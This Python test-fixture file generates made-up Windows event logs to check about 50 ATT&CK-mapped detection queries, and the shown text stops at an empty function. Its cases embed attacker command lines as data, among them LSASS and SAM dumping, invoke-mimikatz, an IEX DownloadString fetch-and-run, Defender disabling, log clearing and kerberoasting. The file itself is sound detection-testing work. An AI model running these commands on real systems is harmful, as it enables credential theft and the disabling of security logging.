"""Made-up events that test the reader and the 50 queries. Nothing here comes from a dataset.

Each entry in CASES becomes one small test file per format: XML, JSON and, where Windows has a message
template below, Splunk's text export. The templates follow the layout of Windows' own messages and were not
derived from the label table in scripts/events.py, so that table is really tested. Values are often raw codes
where a real export may show words; the last block tests some of those words.
"""
import datetime as dt, json
from xml.sax.saxutils import escape, quoteattr

SYSMON, SECURITY, SYSTEM = "Microsoft-Windows-Sysmon/Operational", "Security", "System"
POWERSHELL = "Microsoft-Windows-PowerShell/Operational"
PROVIDER = {SYSMON: "Microsoft-Windows-Sysmon", SECURITY: "Microsoft-Windows-Security-Auditing", SYSTEM: "Service Control Manager",
            POWERSHELL: "Microsoft-Windows-PowerShell"}
SUBJECT = "Subject:\n\tSecurity ID:\t\tS-1-5-21-1-2-3-1001\n\tAccount Name:\t\t{SubjectUserName}\n\tAccount Domain:\t\tLAB\n\tLogon ID:\t\t0x3E7\n\n"
MEMBER = "Member:\n\tSecurity ID:\t\tS-1-5-21-1-2-3-1105\n\tAccount Name:\t\tcn=new,dc=lab\n\n"
OBJECT = ("{Verb}\n\n" + SUBJECT + "Object:\n\tObject Server:\t\tSecurity\n\tObject Type:\t\tProcess\n\tObject Name:\t\t{ObjectName}\n\tHandle ID:\t\t0x1a4\n\n"
          "Process Information:\n\tProcess ID:\t\t0x4d4\n\tProcess Name:\t\t{ProcessName}\n\nAccess Request Information:\n\tAccesses:\t\tRead\n\t\n\tAccess Mask:\t\t{AccessMask}\n")
TASK = "Task Information:\n\tTask Name: \t\t\\Demo\n\t"
SHARE = (SUBJECT + "Network Information:\t\n\tObject Type:\t\tFile\n\tSource Address:\t\t{IpAddress}\n\tSource Port:\t\t50000\n\t\n"
         "Share Information:\n\tShare Name:\t\t{ShareName}\n\tShare Path:\t\t\\??\\C:\\\n")
TEXT = {
    4624: "An account was successfully logged on.\n\n" + SUBJECT + "Logon Information:\n\tLogon Type:\t\t{LogonType}\n\tRestricted Admin Mode:\t-\n\n"
          "New Logon:\n\tSecurity ID:\t\tS-1-5-21-1-2-3-1002\n\tAccount Name:\t\tbob\n\nNetwork Information:\n\tWorkstation Name:\tPC2\n\tSource Network Address:\t{IpAddress}\n\tSource Port:\t\t0\n",
    4625: "An account failed to log on.\n\n" + SUBJECT + "Logon Type:\t\t\t{LogonType}\n\nAccount For Which Logon Failed:\n\tSecurity ID:\t\tNULL SID\n\tAccount Name:\t\tbob\n\n"
          "Failure Information:\n\tFailure Reason:\t\tUnknown user name or bad password.\n\tStatus:\t\t\t0xC000006D\n\nNetwork Information:\n\tWorkstation Name:\tPC2\n\tSource Network Address:\t{IpAddress}\n\tSource Port:\t\t0\n",
    4662: "An operation was performed on an object.\n\nSubject :\n\tSecurity ID:\t\tS-1-5-21-1-2-3-1001\n\tAccount Name:\t\t{SubjectUserName}\n\tAccount Domain:\t\tLAB\n\tLogon ID:\t\t0x3E7\n\n"
          "Object:\n\tObject Server:\t\tDS\n\tObject Type:\t\t{ObjectType}\n\tObject Name:\t\tDC=lab\n\tHandle ID:\t\t0x0\n\nOperation:\n\tOperation Type:\t\tObject Access\n\tAccesses:\t\tControl Access\n\t\t\t\t\n"
          "\tAccess Mask:\t\t{AccessMask}\n\tProperties:\t\t{Properties}\n\nAdditional Information:\n\tParameter 1:\t\t-\n\tParameter 2:\t\t\n",
    4663: OBJECT.replace("{Verb}", "An attempt was made to access an object."),
    4688: "A new process has been created.\n\nCreator " + SUBJECT + "Target Subject:\n\tSecurity ID:\t\tNULL SID\n\tAccount Name:\t\t-\n\nProcess Information:\n\tNew Process ID:\t\t0x1a2c\n"
          "\tNew Process Name:\t{NewProcessName}\n\tToken Elevation Type:\tTokenElevationTypeDefault (1)\n\tMandatory Label:\t\tMandatory Label\\High Mandatory Level\n\tCreator Process ID:\t0x3f8\n"
          "\tCreator Process Name:\t{ParentProcessName}\n\tProcess Command Line:\t{CommandLine}\n\nToken Elevation Type indicates the type of token that was assigned to the new process.\n",
    4698: "A scheduled task was created.\n\n" + SUBJECT + TASK + "Task Content: \t\t{TaskContent}\n\t\n",
    4702: "A scheduled task was updated.\n\n" + SUBJECT + TASK + "Task New Content: \t\t{TaskContentNew}\n\t\n",
    4719: "System audit policy was changed.\n\n" + SUBJECT + "Audit Policy Change:\n\tCategory:\t\tSystem\n\tSubcategory:\t\tSecurity State Change\n\tSubcategory GUID:\t{{0cce9210-69ae-11d9-bed3-505054503030}}\n\tChanges:\t\t{AuditPolicyChanges}\n",
    4720: "A user account was created.\n\n" + SUBJECT + "New Account:\n\tSecurity ID:\t\tS-1-5-21-1-2-3-1106\n\tAccount Name:\t\t{TargetUserName}\n\tAccount Domain:\t\tLAB\n\nAttributes:\n\tSAM Account Name:\t{TargetUserName}\n",
    4724: "An attempt was made to reset an account's password.\n\n" + SUBJECT + "Target Account:\n\tSecurity ID:\t\tS-1-5-21-1-2-3-1106\n\tAccount Name:\t\tbob\n",
    4728: "A member was added to a security-enabled global group.\n\n" + SUBJECT + MEMBER + "Group:\n\tSecurity ID:\t\t{TargetSid}\n\tGroup Name:\t\t{TargetUserName}\n\tGroup Domain:\t\tLAB\n",
    4732: "A member was added to a security-enabled local group.\n\n" + SUBJECT + MEMBER + "Group:\n\tSecurity ID:\t\t{TargetSid}\n\tGroup Name:\t\t{TargetUserName}\n\tGroup Domain:\t\tBuiltin\n",
    4756: "A member was added to a security-enabled universal group.\n\n" + SUBJECT + MEMBER + "Group:\n\tSecurity ID:\t\t{TargetSid}\n\tAccount Name:\t\t{TargetUserName}\n\tAccount Domain:\t\tLAB\n",
    4741: "A computer account was created.\n\n" + SUBJECT + "New Computer Account:\n\tSecurity ID:\t\tS-1-5-21-1-2-3-1107\n\tAccount Name:\t\t{TargetUserName}\n\tAccount Domain:\t\tLAB\n",
    4768: "A Kerberos authentication ticket (TGT) was requested.\n\nAccount Information:\n\tAccount Name:\t\t{TargetUserName}\n\tSupplied Realm Name:\tLAB\n\nService Information:\n\tService Name:\t\tkrbtgt\n\n"
          "Network Information:\n\tClient Address:\t\t::ffff:10.0.0.5\n\tClient Port:\t\t50000\n\nAdditional Information:\n\tTicket Options:\t\t0x40810010\n\tResult Code:\t\t{Status}\n\tTicket Encryption Type:\t0x17\n\tPre-Authentication Type:\t{PreAuthType}\n",
    4769: "A Kerberos service ticket was requested.\n\nAccount Information:\n\tAccount Name:\t\tann@LAB\n\tAccount Domain:\t\tLAB\n\nService Information:\n\tService Name:\t\t{ServiceName}\n\tService ID:\t\tS-1-5-21-1-2-3-1108\n\n"
          "Additional Information:\n\tTicket Options:\t\t0x40810000\n\tTicket Encryption Type:\t{TicketEncryptionType}\n\tFailure Code:\t\t{Status}\n",
    4771: "Kerberos pre-authentication failed.\n\nAccount Information:\n\tSecurity ID:\t\tS-1-5-21-1-2-3-1002\n\tAccount Name:\t\tbob\n\nNetwork Information:\n\tClient Address:\t\t{IpAddress}\n\tClient Port:\t\t50000\n\n"
          "Additional Information:\n\tTicket Options:\t\t0x40810010\n\tFailure Code:\t\t{Status}\n\tPre-Authentication Type:\t2\n",
    4776: "The computer attempted to validate the credentials for an account.\n\nAuthentication Package:\tMICROSOFT_AUTHENTICATION_PACKAGE_V1_0\nLogon Account:\tbob\nSource Workstation:\t{Workstation}\nError Code:\t{Status}\n",
    4794: "An attempt was made to set the Directory Services Restore Mode administrator password.\n\n" + SUBJECT + "Additional Information:\n\tCaller Workstation:\tDC1\n\tStatus Code:\t0x0\n",
    5140: "A network share object was accessed.\n\t\n" + SHARE,
    5145: "A network share object was checked to see whether client can be granted desired access.\n\t\n" + SHARE + "\tRelative Target Name:\t{RelativeTargetName}\n\nAccess Request Information:\n\tAccess Mask:\t\t0x12019F\n",
    7045: "A service was installed in the system.\n\nService Name:  {ServiceName}\nService File Name:  {ImagePath}\nService Type:  user mode service\nService Start Type:  demand start\nService Account:  LocalSystem",
    4103: "{Payload}\n\n\nContext:\n        Severity = Informational\n        Host Name = ConsoleHost\n\n\nUser Data:\n\n",
    4104: "Creating Scriptblock text (1 of 1):\n{ScriptBlockText}\n\nScriptBlock ID: 11111111-2222-3333-4444-555555555555\nPath: ",
    1100: "The event logging service has shut down.", 1102: "The audit log was cleared.\nSubject:\n\tSecurity ID:\tS-1-5-21-1\n\tAccount Name:\tann\n",
    104: "The Application log file was cleared.",
}
CASES, ALL = [], ("xml", "json", "text")


def add(rule, fires, channel, eid, *events, only=ALL, provider=None, seconds=None, **data):
    """fires: False, True, or the number of events the query must count in the file.
    events: several field sets for one file (default: one, from the keyword arguments). seconds: when each happens."""
    CASES.append({"rule": rule, "fires": fires, "channel": channel, "eid": eid, "events": list(events) or [data], "formats": only,
                  "provider": provider or PROVIDER[channel], "seconds": seconds})


def proc(rule, fires, image, cmd, parent="C:\\Windows\\explorer.exe", audit=None, **sysmon):
    """A process start, as Sysmon 1 and as Security 4688. audit: expected result for 4688 if it differs."""
    add(rule, fires, SYSMON, 1, only=("xml", "json"), Image=image, CommandLine=cmd, ParentImage=parent, **sysmon)
    add(rule, fires if audit is None else audit, SECURITY, 4688, SubjectUserName="ann", NewProcessName=image, CommandLine=cmd, ParentProcessName=parent)


W = "C:\\Windows\\System32\\"
PS = W + "WindowsPowerShell\\v1.0\\powershell.exe"

# T1003
R = "t1003_credential_dump_commandline"
proc(R, True, "C:\\Tools\\procdump.exe", "procdump.exe -ma lsass.exe out.dmp")
proc(R, True, W + "reg.exe", "reg SAVE HKLM\\SAM sam.hiv")
proc(R, True, W + "cmd.exe", "copy C:\\Windows\\NTDS\\ntds.dit\nsecond line")
proc(R, False, "C:\\Tools\\procdump.exe", "procdump.exe -ma notepad.exe out.dmp")
R = "t1003_credential_dump_powershell"
add(R, True, POWERSHELL, 4104, ScriptBlockText="function x {\n\n  invoke-mimikatz -DumpCreds\n}")
add(R, True, "PowerShellCore/Operational", 4104, ScriptBlockText="Out-Minidump", provider="PowerShellCore")
add(R, False, POWERSHELL, 4104, ScriptBlockText="Get-Process | Out-File p.txt")
R = "t1003_dcsync_replication_request"
SYNC = "Control Access\n\t\t{1131f6ad-9c07-11d1-f79f-00c04fc2dcd2}\n\t{19195a5b-6da0-11d0-afd3-00c04fd930c9}"
for name, fires in (("ann", True), ("DC1$", False)):
    add(R, fires, SECURITY, 4662, SubjectUserName=name, ObjectType="domainDNS", AccessMask="0x100", Properties=SYNC)
R = "t1003_lsass_handle_request_security"
LSASS = "\\Device\\HarddiskVolume2\\Windows\\System32\\lsass.exe"
add(R, True, SECURITY, 4663, SubjectUserName="ann", ObjectName=LSASS, ProcessName="C:\\x.exe", AccessMask="0x10")
add(R, True, SECURITY, 4656, only=("xml", "json"), SubjectUserName="ann", ObjectName=LSASS, ProcessName="C:\\x.exe", AccessMask="0x1410")
add(R, False, SECURITY, 4663, SubjectUserName="ann", ObjectName=LSASS, ProcessName=W + "svchost.exe", AccessMask="0x10")
R = "t1003_lsass_memory_access_sysmon"
for source, fires in (("C:\\x.exe", True), ("C:\\Program Files\\Windows Defender\\MsMpEng.exe", False)):
    add(R, fires, SYSMON, 10, only=("xml", "json"), SourceImage=source, TargetImage=W + "lsass.exe", GrantedAccess="0x1010")
R = "t1003_sam_registry_handle_security"
for source, fires in (("C:\\x.exe", True), (W + "lsass.exe", False)):
    add(R, fires, SECURITY, 4663, SubjectUserName="ann", ObjectName="\\REGISTRY\\MACHINE\\SAM\\SAM\\Domains\\Account\\Users", ProcessName=source, AccessMask="0x1")

# T1021
R = "t1021_admin_share_access_remote"
for ip, name, fires in (("10.0.0.5", "ann", True), ("127.0.0.1", "ann", False), ("10.0.0.5", "PC1$", False)):
    add(R, fires, SECURITY, 5140, SubjectUserName=name, IpAddress=ip, ShareName="\\\\*\\C$")
add(R, True, SECURITY, 5145, SubjectUserName="ann", IpAddress="10.0.0.5", ShareName="\\\\*\\ADMIN$", RelativeTargetName="x.exe")
R = "t1021_dcom_mmc_child_process"
proc(R, True, W + "cmd.exe", "cmd.exe /c whoami", W + "mmc.exe", audit=False, ParentCommandLine="mmc.exe -Embedding")
proc(R, False, W + "cmd.exe", "cmd.exe /c whoami", W + "mmc.exe", ParentCommandLine="mmc.exe eventvwr.msc")
R = "t1021_rdp_remote_interactive_logon"
for kind, fires in (("10", True), ("3", False)):
    add(R, fires, SECURITY, 4624, SubjectUserName="PC1$", LogonType=kind, IpAddress="10.0.0.5")
R = "t1021_remote_exec_named_pipes"
for ip, target, fires in (("10.0.0.5", "PSEXESVC-PC1-1-stdin", True), ("10.0.0.5", "srvsvc", False), ("::1", "svcctl", False)):
    add(R, fires, SECURITY, 5145, SubjectUserName="ann", IpAddress=ip, ShareName="\\\\*\\IPC$", RelativeTargetName=target)
R = "t1021_winrm_remote_shell_child"
proc(R, True, W + "whoami.exe", "whoami", W + "wsmprovhost.exe")
proc(R, False, W + "conhost.exe", "conhost.exe 0x4", W + "wsmprovhost.exe")

# T1047, T1053, T1059
R = "t1047_wmic_remote_process_create"
proc(R, True, W + "wbem\\WMIC.exe", "wmic /node:PC2 process call create calc.exe")
proc(R, False, W + "wbem\\WMIC.exe", "wmic process list")
R = "t1047_wmiprvse_spawns_shell"
proc(R, True, W + "cmd.exe", "cmd.exe /Q /c dir", W + "wbem\\WmiPrvSE.exe")
proc(R, False, W + "notepad.exe", "notepad.exe", W + "wbem\\WmiPrvSE.exe")
R = "t1053_scheduled_task_suspicious_action"
XMLTASK = "<?xml version=\"1.0\"?>\n<Task>\n  <Actions>\n    <Exec><Command>{}</Command></Exec>\n  </Actions>\n</Task>"
for command, fires in ((PS, True), ("C:\\Program Files\\App\\update.exe", False)):
    add(R, fires, SECURITY, 4698, SubjectUserName="ann", TaskContent=XMLTASK.format(command))
    add(R, fires, SECURITY, 4702, SubjectUserName="ann", TaskContentNew=XMLTASK.format(command))
R = "t1053_schtasks_create_commandline"
proc(R, True, W + "schtasks.exe", "schtasks /create /tn a /tr \"C:\\Users\\Public\\a.exe\" /sc daily")
proc(R, True, W + "schtasks.exe", "schtasks /create /tn a /tr a.exe /ru \"NT AUTHORITY\\SYSTEM\"")
proc(R, False, W + "schtasks.exe", "schtasks /query /tn a")
R = "t1059_powershell_encoded_command"
proc(R, True, PS, "powershell.exe -NoP -eNc SQBFAFgAIAAoAE4AZQB3AC0A")
proc(R, False, PS, "powershell.exe -Command Get-Process")
add(R, True, SYSMON, 1, only=("xml", "json"), Image="C:\\x.exe", OriginalFileName="PowerShell.EXE", CommandLine="x /e SQBFAFgAIAAoAE4AZQB3AC0A")
R = "t1059_powershell_scriptblock_offensive"
add(R, True, POWERSHELL, 4104, ScriptBlockText="IEX (New-Object Net.WebClient).DownloadString('http://10.0.0.9/a')")
add(R, True, POWERSHELL, 4104, ScriptBlockText="[System.Reflection.Assembly]::Load($b)")
add(R, False, POWERSHELL, 4104, ScriptBlockText="(New-Object Net.WebClient).DownloadString('http://10.0.0.9/a')")

# T1070
R = "t1070_event_log_cleared_system"
add(R, True, SYSTEM, 104, provider="Microsoft-Windows-Eventlog")
add(R, False, SYSTEM, 104, provider="Other")
R = "t1070_log_clear_commandline"
proc(R, True, W + "wevtutil.exe", "wevtutil.exe cl System")
proc(R, True, PS, "powershell (Get-Item a).CreationTime = '01/01/2020'")
proc(R, False, W + "wevtutil.exe", "wevtutil.exe el")
R = "t1070_security_log_cleared"
add(R, True, SECURITY, 1102, provider="Microsoft-Windows-Eventlog")
add(R, False, SYSTEM, 1102)

# T1098
R = "t1098_account_security_change"
add(R, True, SECURITY, 4724, SubjectUserName="ann")
add(R, False, SECURITY, 4724, SubjectUserName="PC1$")
add(R, True, SECURITY, 4794, SubjectUserName="ann")
R = "t1098_ad_acl_abuse_rights_granted"
DOMAIN = "%{19195a5b-6da0-11d0-afd3-00c04fd930c9}"
for name, mask, fires in (("ann", "0x40000", True), ("PC1$", "0x40000", False), ("ann", "0x10", False)):
    add(R, fires, SECURITY, 4662, SubjectUserName=name, ObjectType=DOMAIN, AccessMask=mask, Properties="WRITE_DAC")
R = "t1098_ad_sensitive_attribute_modified"
for attribute, dn, fires in (("servicePrincipalName", "CN=bob,DC=lab", True), ("description", "CN=AdminSDHolder,CN=System,DC=lab", True), ("description", "CN=bob,DC=lab", False)):
    add(R, fires, SECURITY, 5136, only=("xml", "json"), SubjectUserName="ann", ObjectDN=dn, AttributeLDAPDisplayName=attribute)
R = "t1098_privileged_group_member_added"
add(R, True, SECURITY, 4728, SubjectUserName="ann", TargetSid="S-1-5-21-1-2-3-512", TargetUserName="renamed")
add(R, True, SECURITY, 4732, SubjectUserName="ann", TargetSid="BUILTIN\\Administrators", TargetUserName="Administrators")
add(R, True, SECURITY, 4756, SubjectUserName="ann", TargetSid="S-1-5-21-1-2-3-519", TargetUserName="Enterprise Admins")
add(R, True, SECURITY, 4756, SubjectUserName="ann", TargetSid="LAB\\Enterprise Admins", TargetUserName="Enterprise Admins")
add(R, False, SECURITY, 4728, SubjectUserName="ann", TargetSid="S-1-5-21-1-2-3-1200", TargetUserName="Staff")
R = "t1098_rid_hijack_registry"
SAMKEY = "HKLM\\SAM\\SAM\\Domains\\Account\\Users\\000001F5\\"
for image, value, fires in (("C:\\x.exe", "F", True), (W + "lsass.exe", "F", False), ("C:\\x.exe", "V", False)):
    add(R, fires, SYSMON, 13, only=("xml", "json"), Image=image, TargetObject=SAMKEY + value, Details="Binary Data")

# T1110: ten or more within five minutes, same file and same group
for R, eid, group, bad, good in (("t1110_failed_logon_burst", 4625, "IpAddress", {"SubjectUserName": "-", "LogonType": "3"}, None),
                                 ("t1110_kerberos_preauth_failure_burst", 4771, "IpAddress", {"Status": "0x18"}, {"Status": "0x12"}),
                                 ("t1110_ntlm_validation_failure_burst", 4776, "Workstation", {"Status": "0xc000006a"}, {"Status": "0x0"})):
    def burst(fires, seconds, groups=("10.0.0.5",), fields=bad, last=None):
        rows = [{**fields, group: groups[i % len(groups)]} for i in range(len(seconds))]
        if last:
            rows[-1] = {**last, group: groups[0]}
        add(R, fires, SECURITY, eid, *rows, seconds=seconds)
    # the first argument is the count the query must return: the number of events that complete a burst
    even = lambda n, step: [i * step for i in range(n)]
    burst(1, even(10, 30))                       # 10 events in 4:30
    burst(1, even(9, 30) + [300])                # exactly 5:00 from first to tenth
    burst(False, even(9, 30) + [301])               # one second too long
    burst(False, even(9, 1))                        # only 9
    burst(3, [0, 0] + [290 + i for i in range(10)])   # crosses a fixed five-minute boundary
    burst(1, list(reversed(even(10, 30))))       # file order is not time order
    burst(False, even(18, 5), ("10.0.0.5", "10.0.0.6"))      # 9 per group
    burst(2, even(20, 5), ("10.0.0.5", "10.0.0.6"))       # 10 per group
    burst(1, even(10, 1), ("",))                 # empty group value is one group
    burst(False, even(9, 1), ("10.0.0.7",))         # two files with 9 each must not add up
    burst(False, even(9, 1), ("10.0.0.7",))
    if good:
        burst(False, even(10, 1), last=good)        # the tenth is not a failure of this kind

# T1136
R = "t1136_hidden_or_computer_like_account_created"
for eid, name, target, fires in ((4720, "ann", "svc$", True), (4720, "ann", "bob", False), (4741, "ann", "PC9$", True), (4741, "DC1$", "PC9$", False)):
    add(R, fires, SECURITY, eid, SubjectUserName=name, TargetUserName=target)
R = "t1136_local_account_created_registry"
for path, fires in (("Names\\bob", True), ("000001F5", False)):
    add(R, fires, SYSMON, 12, only=("xml", "json"), EventType="CreateKey", Image=W + "lsass.exe", TargetObject="HKLM\\SAM\\SAM\\Domains\\Account\\Users\\" + path)
R = "t1136_net_user_add_commandline"
proc(R, True, W + "net1.exe", "net1 user bob Pw1 /ADD")
proc(R, True, PS, "powershell New-LocalUser bob")
proc(R, False, W + "net.exe", "net user bob")
R = "t1136_user_account_created"
add(R, True, SECURITY, 4720, SubjectUserName="ann", TargetUserName="bob")
add(R, False, SECURITY, 4741, SubjectUserName="ann", TargetUserName="PC9$")

# T1543
R = "t1543_sc_create_or_config_binpath"
proc(R, True, W + "sc.exe", "sc.exe create demo binPath= C:\\a.exe")
proc(R, False, W + "sc.exe", "sc.exe query demo")
R = "t1543_service_imagepath_modified_registry"
for image, fires in (("C:\\x.exe", True), (W + "services.exe", False)):
    add(R, fires, SYSMON, 13, only=("xml", "json"), Image=image, TargetObject="HKLM\\System\\CurrentControlSet\\Services\\demo\\ImagePath", Details="C:\\a.exe")
for path, fires in (("%COMSPEC% /Q /c echo a ^> \\\\127.0.0.1\\C$\\o 2^>^&1", True), ("\"C:\\Program Files\\App\\svc.exe\"", False)):
    add("t1543_service_install_suspicious_path_security", fires, SECURITY, 4697, only=("xml", "json"), SubjectUserName="ann", ServiceName="demo", ServiceFileName=path)
    add("t1543_service_install_suspicious_path_system", fires, SYSTEM, 7045, ServiceName="demo", ImagePath=path)

# T1547
RUN = "\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"
R = "t1547_autorun_registry_commandline"
proc(R, True, W + "reg.exe", "reg add HKCU" + RUN + " /v a /d a.exe")
proc(R, False, W + "reg.exe", "reg query HKCU" + RUN)
R = "t1547_autorun_registry_modified"
for path, details, fires in (("HKU\\S-1" + RUN + "\\a", "C:\\a.exe", True), ("HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\Shell", "a.exe", True),
                             ("HKU\\S-1" + RUN + "\\a", "(Empty)", False), ("HKLM\\SOFTWARE\\Other\\a", "1", False)):
    add(R, fires, SYSMON, 13, only=("xml", "json"), Image="C:\\x.exe", TargetObject=path, Details=details)
R = "t1547_autorun_registry_modified_security"
for path, name, fires in (("\\REGISTRY\\USER\\S-1" + RUN, "a", True), ("\\REGISTRY\\MACHINE\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon", "Shell", True),
                          ("\\REGISTRY\\MACHINE\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon", "Other", False)):
    add(R, fires, SECURITY, 4657, only=("xml", "json"), ObjectName=path, ObjectValueName=name, OperationType="%%1905", NewValue="a.exe")
R = "t1547_startup_folder_file_created"
for name, fires in (("a.lnk", True), ("desktop.ini", False)):
    add(R, fires, SYSMON, 11, only=("xml", "json"), Image="C:\\x.exe", TargetFilename="C:\\Users\\ann\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\" + name)

# T1558
R = "t1558_asrep_roasting_no_preauth"
for name, status, kind, fires in (("bob", "0x0", "0", True), ("PC1$", "0x0", "0", False), ("bob", "0x0", "2", False), ("bob", "0x6", "0", False)):
    add(R, fires, SECURITY, 4768, TargetUserName=name, Status=status, PreAuthType=kind)
R = "t1558_kerberoasting_rc4_service_ticket"
for name, kind, fires in (("svc-sql", "0x17", True), ("svc-sql", "0x12", False), ("PC1$", "0x17", False), ("krbtgt", "0x17", False)):
    add(R, fires, SECURITY, 4769, ServiceName=name, TicketEncryptionType=kind, Status="0x0")
R = "t1558_kerberos_ticket_tool_commandline"
proc(R, True, "C:\\x.exe", "x.exe kerberoast /outfile:h")
proc(R, False, "C:\\x.exe", "x.exe golden")

# T1562
R = "t1562_audit_policy_or_eventlog_tampering_security"
add(R, True, SECURITY, 4719, only=("xml", "json"), SubjectUserName="ann", AuditPolicyChanges="%%8448, %%8450")
add(R, True, SECURITY, 4719, only=("text",), SubjectUserName="ann", AuditPolicyChanges="Success removed, Failure removed")
add(R, False, SECURITY, 4719, only=("xml", "json"), SubjectUserName="ann", AuditPolicyChanges="%%8449")
add(R, False, SECURITY, 4719, only=("text",), SubjectUserName="ann", AuditPolicyChanges="Success Added")
add(R, True, SECURITY, 1100, provider="Microsoft-Windows-Eventlog")
R = "t1562_defender_tampering_commandline"
proc(R, True, PS, "powershell Set-MpPreference -DisableRealtimeMonitoring $true")
proc(R, False, PS, "powershell Get-MpPreference")
R = "t1562_defender_tampering_scriptblock"
add(R, True, POWERSHELL, 4104, ScriptBlockText="Add-MpPreference -ExclusionPath C:\\")
add(R, False, POWERSHELL, 4104, ScriptBlockText="Get-MpPreference")
R = "t1562_logging_or_firewall_tampering_commandline"
proc(R, True, W + "auditpol.exe", "auditpol /clear /y")
proc(R, True, W + "netsh.exe", "netsh advfirewall firewall add rule name=a dir=in action=allow")
proc(R, True, W + "reg.exe", "reg add HKLM\\x /v EnableScriptBlockLogging /t REG_DWORD /d 0 /f")
proc(R, False, W + "reg.exe", "reg add HKLM\\x /v EnableScriptBlockLogging /t REG_DWORD /d 1 /f")
R = "t1562_logging_tampering_powershell"
add(R, True, POWERSHELL, 4103, Payload="CommandInvocation(Set-MpPreference): \"Set-MpPreference\"\nParameterBinding(Set-MpPreference): name=\"DisableRealtimeMonitoring\"; value=\"True\"")
add(R, False, POWERSHELL, 4103, Payload="CommandInvocation(Get-Service): \"Get-Service\"")
R = "t1562_logging_tampering_registry"
for eid, path, details, fires in ((13, "HKLM\\System\\CurrentControlSet\\Services\\EventLog\\Start", "DWORD (0x00000004)", True), (12, "HKLM\\System\\CurrentControlSet\\Control\\MiniNt", "", True),
                                  (13, "HKLM\\System\\CurrentControlSet\\Services\\EventLog\\Start", "DWORD (0x00000002)", False)):
    add(R, fires, SYSMON, eid, only=("xml", "json"), Image="C:\\x.exe", TargetObject=path, Details=details)
R = "t1562_logging_tampering_registry_security"
for name, value, fires in (("Start", "4", True), ("Start", "2", False)):
    add(R, fires, SECURITY, 4657, only=("xml", "json"), ObjectName="\\REGISTRY\\MACHINE\\SYSTEM\\ControlSet001\\Services\\EventLog", ObjectValueName=name, OperationType="%%1905", NewValue=value)

# Near misses: one condition of the rule is not met, everything else is.
add("t1558_kerberoasting_rc4_service_ticket", False, SECURITY, 4769, ServiceName="svc-sql", TicketEncryptionType="0x17", Status="0x1b")
for target, access in ((W + "lsass.exe", "0x1000"), (W + "notepad.exe", "0x1010")):
    add("t1003_lsass_memory_access_sysmon", False, SYSMON, 10, only=("xml", "json"), SourceImage="C:\\x.exe", TargetImage=target, GrantedAccess=access)
for target, access in ((LSASS, "0x1000"), ("\\Device\\HarddiskVolume2\\x.exe", "0x10")):
    add("t1003_lsass_handle_request_security", False, SECURITY, 4663, SubjectUserName="ann", ObjectName=target, ProcessName="C:\\x.exe", AccessMask=access)
OTHER = "{aaaaaaaa-bbbb-cccc-dddd-eeeeeeeeeeee}"
add("t1003_dcsync_replication_request", False, SECURITY, 4662, SubjectUserName="ann", ObjectType=DOMAIN, AccessMask="0x100", Properties="Control Access\n\t" + OTHER)
add("t1021_admin_share_access_remote", False, SECURITY, 5140, SubjectUserName="ann", IpAddress="10.0.0.5", ShareName="\\\\*\\Public")
add("t1098_ad_acl_abuse_rights_granted", False, SECURITY, 4662, SubjectUserName="ann", ObjectType="%" + OTHER, AccessMask="0x40000", Properties="WRITE_DAC")
proc("t1053_schtasks_create_commandline", False, W + "schtasks.exe", "schtasks /change /tn a /tr powershell.exe")

# Other branches of the same rules.
add("t1098_ad_acl_abuse_rights_granted", True, SECURITY, 4662, SubjectUserName="ann", ObjectType="%" + OTHER, AccessMask="0x100", Properties="Control Access\n\t{00299570-246d-11d0-a768-00aa006e0529}")
proc("t1021_dcom_mmc_child_process", True, W + "cmd.exe", "cmd.exe /c whoami", "C:\\Office\\EXCEL.EXE", audit=False, ParentCommandLine="EXCEL.EXE /automation -Embedding")
add("t1562_logging_tampering_registry", True, SYSMON, 13, only=("xml", "json"), Image="C:\\x.exe", TargetObject="HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\\DisableAntiSpyware", Details="DWORD (0x00000001)")

# The audit branch of five registry rules. It works on the wording the rule expects, and stays silent on what
# Windows really stores in 4657: a code for the operation, and the value name in its own field (PREREG.md, 3.3).
for R, key, value, new, words, code in (
        ("t1098_rid_hijack_registry", SAMKEY.rstrip("\\"), "F", "1", "Existing registry value modified", "%%1905"),
        ("t1136_local_account_created_registry", "\\REGISTRY\\MACHINE\\SAM\\SAM\\Domains\\Account\\Users\\Names", "bob", "1", "New registry value created", "%%1904"),
        ("t1543_service_imagepath_modified_registry", "HKLM\\SYSTEM\\CurrentControlSet\\Services\\demo", "ImagePath", "C:\\a.exe", "Existing registry value modified", "%%1905"),
        ("t1547_autorun_registry_modified", "\\REGISTRY\\USER\\S-1" + RUN, "a", "C:\\a.exe", "Existing registry value modified", "%%1905"),
        ("t1562_logging_tampering_registry", "HKLM\\SYSTEM\\CurrentControlSet\\Services\\EventLog", "Start", "DWORD (0x00000004)", "Existing registry value modified", "%%1905")):
    add(R, True, SECURITY, 4657, only=("xml", "json"), ObjectName=key + "\\" + value, OperationType=words, NewValue=new, ProcessName="C:\\x.exe")
    add(R, False, SECURITY, 4657, only=("xml", "json"), ObjectName=key, ObjectValueName=value, OperationType=code, NewValue=new, ProcessName="C:\\x.exe")

# Text exports where Windows wrote words instead of the raw value (PREREG.md, 3.2). The first is a known miss.
add("t1098_ad_acl_abuse_rights_granted", False, SECURITY, 4662, only=("text",), SubjectUserName="ann", ObjectType="domainDNS", AccessMask="0x40000", Properties="WRITE_DAC")
add("t1098_privileged_group_member_added", True, SECURITY, 4728, only=("text",), SubjectUserName="ann", TargetSid="LAB\\Domain Admins", TargetUserName="Domain Admins")

# Values that a loader could damage. No rule looks at these; they are compared after loading.
add(None, False, SYSMON, 255, only=("xml", "json"), A="007", B="0x10", C="true", D="2024-01-01T00:00:00Z", E="{\"a\": [1, 2]}", F="\u00e9 \u4e2d \U0001f600", G="tab\tquote\" 'single' \\back\\ <&>",
    H="line1\nline2", I="", J="x" * 32000, K="null", L="[]",
    M="2024-01-01 02:03:04.123", N="2024-01-01T02:03:04.123456789Z", O="2024-01-01", P="01/02/2024", Q="1.02:03:04", R="2024-01-01T02:03:04+05:30", S="at 2024-01-01T00:00:00Z",
    T="11111111-2222-3333-4444-555555555555", U="1e5", V="2024-01-01T02:03:04")


def files():
